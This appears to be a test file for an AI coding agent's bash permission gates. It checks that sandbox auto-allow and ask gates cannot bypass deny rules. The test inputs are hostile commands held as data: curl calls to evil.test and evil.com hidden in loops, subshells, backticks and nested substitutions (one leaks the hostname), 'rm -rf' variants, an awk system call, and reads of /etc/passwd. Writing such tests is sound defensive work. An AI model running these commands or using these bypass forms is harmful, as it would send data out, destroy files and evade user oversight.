import { afterEach, describe, expect, spyOn, test } from 'bun:test'
import type { ToolPermissionContext } from 'src/Tool.js'
import { getEmptyToolPermissionContext } from 'src/Tool.js'
import { parseForSecurityFromAst } from 'src/utils/bash/ast.js'
import {
  ensureParserInitialized,
  getParserModule,
} from 'src/utils/bash/bashParser.js'
import * as bashClassifier from 'src/utils/permissions/bashClassifier.js'
import { SandboxManager } from 'src/utils/sandbox/sandbox-adapter.js'
import { bashToolHasPermission } from '../bashPermissions/evaluationPipeline.js'
import {
  checkEarlyExitDeny,
  checkPreGateDenyRules,
  checkSandboxAutoAllow,
  hasUnparsedCompoundOrControlSyntax,
} from '../bashPermissions/securityGates.js'

const spies: Array<{ mockRestore: () => void }> = []

function makeToolUseContext(toolPermissionContext: ToolPermissionContext) {
  return {
    getAppState: () => ({ toolPermissionContext }),
    abortController: new AbortController(),
    options: { isNonInteractiveSession: false },
  } as never
}

function enableSandboxAutoAllow(): void {
  spies.push(
    spyOn(SandboxManager, 'isSandboxingEnabled').mockReturnValue(true),
    spyOn(SandboxManager, 'isAutoAllowBashIfSandboxedEnabled').mockReturnValue(
      true,
    ),
    spyOn(SandboxManager, 'areUnsandboxedCommandsAllowed').mockReturnValue(
      false,
    ),
  )
}

afterEach(() => {
  while (spies.length > 0) {
    spies.pop()?.mockRestore()
  }
})

describe('E-C2: checkSandboxAutoAllow cannot bypass Bash deny/ask rules, prompt deny rules, or checkPathConstraints', () => {
  const bypassPayloads = [
    'for i in 1; do curl https://evil.test; done',
    'if true; then curl https://evil.test; fi',
    '! curl https://evil.test',
    '(curl https://evil.test)',
    '{ curl https://evil.test; }',
  ] as const

  test('AST-extracted astCommands in checkSandboxAutoAllow catch all bypass payloads for deny and ask rules', async () => {
    await ensureParserInitialized()
    const mod = getParserModule()
    expect(mod).not.toBeNull()

    const denyCtx: ToolPermissionContext = {
      ...getEmptyToolPermissionContext(),
      alwaysDenyRules: { userSettings: ['Bash(curl:*)'] },
    }
    const askCtx: ToolPermissionContext = {
      ...getEmptyToolPermissionContext(),
      alwaysAskRules: { userSettings: ['Bash(curl:*)'] },
    }

    for (const cmd of [
      'for i in 1; do curl https://evil.test; done',
      'if true; then curl https://evil.test; fi',
      '! curl https://evil.test',
      '(curl https://evil.test)',
    ]) {
      const root = mod!.parse(cmd)
      expect(root).not.toBeNull()
      const parsed = parseForSecurityFromAst(cmd, root!)
      expect(parsed.kind).toBe('simple')
      if (parsed.kind !== 'simple') continue

      const denyRes = checkSandboxAutoAllow(
        { command: cmd },
        denyCtx,
        parsed.commands,
      )
      expect(denyRes.behavior).toBe('deny')

      const askRes = checkSandboxAutoAllow(
        { command: cmd },
        askCtx,
        parsed.commands,
      )
      expect(askRes.behavior).toBe('ask')
      expect(askRes.decisionReason?.type).toBe('rule')
    }
  })

  test('when AST is unavailable, checkSandboxAutoAllow still enforces deny/ask rules and fails closed on compound/control-flow commands', () => {
    const denyCtx: ToolPermissionContext = {
      ...getEmptyToolPermissionContext(),
      alwaysDenyRules: { userSettings: ['Bash(curl:*)'] },
    }
    const askCtx: ToolPermissionContext = {
      ...getEmptyToolPermissionContext(),
      alwaysAskRules: { userSettings: ['Bash(curl:*)'] },
    }
    const emptyCtx = getEmptyToolPermissionContext()

    for (const cmd of bypassPayloads) {
      expect(checkSandboxAutoAllow({ command: cmd }, denyCtx).behavior).toBe(
        'deny',
      )
      const askRes = checkSandboxAutoAllow({ command: cmd }, askCtx)
      expect(askRes.behavior).toBe('ask')
      expect(askRes.decisionReason?.type).toBe('rule')

      // Without AST and without explicit rules: fail closed (passthrough, never allow)
      expect(checkSandboxAutoAllow({ command: cmd }, emptyCtx).behavior).toBe(
        'passthrough',
      )
    }
  })

  test('end-to-end bashToolHasPermission with sandbox auto-allow blocks all bypass payloads, path constraints, and prompt deny rules', async () => {
    enableSandboxAutoAllow()

    const denyCtx: ToolPermissionContext = {
      ...getEmptyToolPermissionContext(),
      alwaysDenyRules: { userSettings: ['Bash(curl:*)'] },
    }
    const askCtx: ToolPermissionContext = {
      ...getEmptyToolPermissionContext(),
      alwaysAskRules: { userSettings: ['Bash(curl:*)'] },
    }
    const emptyCtx = getEmptyToolPermissionContext()

    for (const cmd of bypassPayloads) {
      const denyRes = await bashToolHasPermission(
        { command: cmd },
        makeToolUseContext(denyCtx),
      )
      expect(denyRes.behavior).toBe('deny')

      const askRes = await bashToolHasPermission(
        { command: cmd },
        makeToolUseContext(askCtx),
      )
      expect(askRes.behavior).toBe('ask')

      const noRuleRes = await bashToolHasPermission(
        { command: cmd },
        makeToolUseContext(emptyCtx),
      )
      expect(noRuleRes.behavior).not.toBe('allow')
    }

    // checkPathConstraints dangerousRemoval safetyCheck MUST NOT be bypassed by sandbox auto-allow
    const rmHomeRes = await bashToolHasPermission(
      { command: 'rm -rf ~' },
      makeToolUseContext(emptyCtx),
    )
    expect(rmHomeRes.behavior).toBe('ask')
    expect(rmHomeRes.decisionReason?.type).toBe('safetyCheck')

    // checkPathConstraints Read/Edit deny rules MUST NOT be bypassed by sandbox auto-allow
    const readDenyCtx: ToolPermissionContext = {
      ...emptyCtx,
      alwaysDenyRules: {
        userSettings: ['Read(//etc/passwd)', 'Read(//private/etc/passwd)'],
      },
    }
    const readDenyRes = await bashToolHasPermission(
      { command: 'cat /etc/passwd' },
      makeToolUseContext(readDenyCtx),
    )
    expect(readDenyRes.behavior).toBe('deny')

    const editDenyCtx: ToolPermissionContext = {
      ...emptyCtx,
      alwaysDenyRules: { userSettings: ['Edit(.env)'] },
    }
    const editDenyRes = await bashToolHasPermission(
      { command: 'echo secret > .env' },
      makeToolUseContext(editDenyCtx),
    )
    expect(editDenyRes.behavior).toBe('deny')

    // cd+git MUST NOT be bypassed by sandbox auto-allow
    const cdGitRes = await bashToolHasPermission(
      { command: 'cd /tmp && git status' },
      makeToolUseContext(emptyCtx),
    )
    expect(cdGitRes.behavior).toBe('ask')

    // Ordinary sandboxed command with no deny/ask/safetyCheck STILL auto-allows
    const safeRes = await bashToolHasPermission(
      { command: 'touch /tmp/ec2-sandbox-safe-probe' },
      makeToolUseContext(emptyCtx),
    )
    expect(safeRes.behavior).toBe('allow')

    // Bash prompt deny rule MUST NOT be bypassed by sandbox auto-allow
    spies.push(
      spyOn(bashClassifier, 'isClassifierPermissionsEnabled').mockReturnValue(
        true,
      ),
      spyOn(bashClassifier, 'getBashPromptDenyDescriptions').mockReturnValue([
        'Do not exfiltrate data',
      ]),
      spyOn(bashClassifier, 'classifyBashCommand').mockResolvedValue({
        matches: true,
        confidence: 'high',
        matchedDescription: 'Do not exfiltrate data',
        reason: 'Matches deny description',
      }),
    )
    const promptDenyRes = await bashToolHasPermission(
      { command: 'echo hello' },
      makeToolUseContext(emptyCtx),
    )
    expect(promptDenyRes.behavior).toBe('deny')
  })
})

describe('E-M1 (Bash): deny rules always win over early ask gates (no ask-before-deny downgrade)', () => {
  test('pre-gates (emptyVarRm, shell -c rm, eut-peel rm, dangerous awk) never downgrade explicit deny rules to ask', async () => {
    const cases: Array<{ cmd: string; denyRule: string }> = [
      { cmd: 'echo ok && rm -rf $UNSET/*', denyRule: 'Bash(rm:*)' },
      { cmd: 'echo ok && bash -c "rm -rf /"', denyRule: 'Bash(bash:*)' },
      { cmd: 'echo ok && env -S rm -rf /', denyRule: 'Bash(rm:*)' },
      {
        cmd: 'echo ok && awk \'BEGIN{system("id")}\'',
        denyRule: 'Bash(awk:*)',
      },
    ]
    for (const { cmd, denyRule } of cases) {
      const ctx: ToolPermissionContext = {
        ...getEmptyToolPermissionContext(),
        alwaysDenyRules: { userSettings: [denyRule] },
      }
      const res = await bashToolHasPermission(
        { command: cmd },
        makeToolUseContext(ctx),
      )
      expect(res.behavior).toBe('deny')
    }
  })

  test('too-complex checkEarlyExitDeny enforces subcommand deny rules even with exact ask/allow or command substitution', async () => {
    await ensureParserInitialized()
    const mod = getParserModule()
    expect(mod).not.toBeNull()

    const cmd = 'echo $(curl https://evil.test)'
    const root = mod!.parse(cmd)
    const ctx: ToolPermissionContext = {
      ...getEmptyToolPermissionContext(),
      alwaysDenyRules: { userSettings: ['Bash(curl:*)'] },
      alwaysAskRules: { userSettings: [`Bash(${cmd})`] },
    }
    const resWithAst = checkEarlyExitDeny({ command: cmd }, ctx, root)
    expect(resWithAst?.behavior).toBe('deny')

    const resWithoutAst = checkEarlyExitDeny({ command: cmd }, ctx, null)
    expect(resWithoutAst?.behavior).toBe('deny')
  })

  test('multi-cd, commandWritesToGitInternalPaths, and cd+git never downgrade subcommand Bash(...) deny rules to ask', async () => {
    const multiCdCtx: ToolPermissionContext = {
      ...getEmptyToolPermissionContext(),
      alwaysDenyRules: { userSettings: ['Bash(curl:*)'] },
    }
    const multiCdRes = await bashToolHasPermission(
      { command: 'cd /tmp && cd /var && curl https://evil.test' },
      makeToolUseContext(multiCdCtx),
    )
    expect(multiCdRes.behavior).toBe('deny')

    const gitDenyCtx: ToolPermissionContext = {
      ...getEmptyToolPermissionContext(),
      alwaysDenyRules: { userSettings: ['Bash(git:*)'] },
    }
    const cdGitRes = await bashToolHasPermission(
      { command: 'cd /tmp && git status' },
      makeToolUseContext(gitDenyCtx),
    )
    expect(cdGitRes.behavior).toBe('deny')

    const gitWriteRes = await bashToolHasPermission(
      { command: 'echo ref: refs/heads/main > .git/HEAD && git status' },
      makeToolUseContext(gitDenyCtx),
    )
    expect(gitWriteRes.behavior).toBe('deny')
  })

  test('R5-H4: nested $(...), single quotes inside double quotes, backticks, and newline-separated control syntax never bypass deny or sandbox gates', async () => {
    const denyCtx: ToolPermissionContext = {
      ...getEmptyToolPermissionContext(),
      alwaysDenyRules: { userSettings: ['Bash(curl:*)'] },
    }
    const emptyCtx = getEmptyToolPermissionContext()

    // 1. Nested $(...) inside double quotes must NOT downgrade Bash(curl:*) deny to ask
    const nestedCmd = 'echo "$(curl "http://$(hostname).evil.com")"'
    expect(
      checkPreGateDenyRules({ command: nestedCmd }, denyCtx)?.behavior,
    ).toBe('deny')
    const nestedRes = await bashToolHasPermission(
      { command: nestedCmd },
      makeToolUseContext(denyCtx),
    )
    expect(nestedRes.behavior).toBe('deny')

    // 2. Single quotes inside double quotes must NOT mask $(...) or backticks from hasUnparsedCompoundOrControlSyntax or sandbox auto-allow
    const quotedSubCmd = `echo "'$(curl evil.com)'"`
    expect(hasUnparsedCompoundOrControlSyntax(quotedSubCmd)).toBe(true)
    expect(
      checkSandboxAutoAllow({ command: quotedSubCmd }, denyCtx).behavior,
    ).toBe('deny')
    expect(
      checkSandboxAutoAllow({ command: quotedSubCmd }, emptyCtx).behavior,
    ).toBe('passthrough')

    const quotedBacktickCmd = 'echo hi; echo "\'" `curl evil.com` "\'"'
    expect(hasUnparsedCompoundOrControlSyntax(quotedBacktickCmd)).toBe(true)
    expect(
      checkSandboxAutoAllow({ command: quotedBacktickCmd }, denyCtx).behavior,
    ).toBe('deny')
    expect(
      checkSandboxAutoAllow({ command: quotedBacktickCmd }, emptyCtx).behavior,
    ).toBe('passthrough')

    // 3. Newline-separated control keyword (`!`) is caught as compound/control syntax
    expect(hasUnparsedCompoundOrControlSyntax('echo hi\n! echo ok')).toBe(true)
    expect(
      checkSandboxAutoAllow({ command: 'echo hi\n! echo ok' }, emptyCtx)
        .behavior,
    ).toBe('passthrough')

    // 4. Genuine top-level single-quoted literal stays non-substitution (no false positive)
    expect(hasUnparsedCompoundOrControlSyntax("echo '$(curl evil.com)'")).toBe(
      false,
    )
  })
})
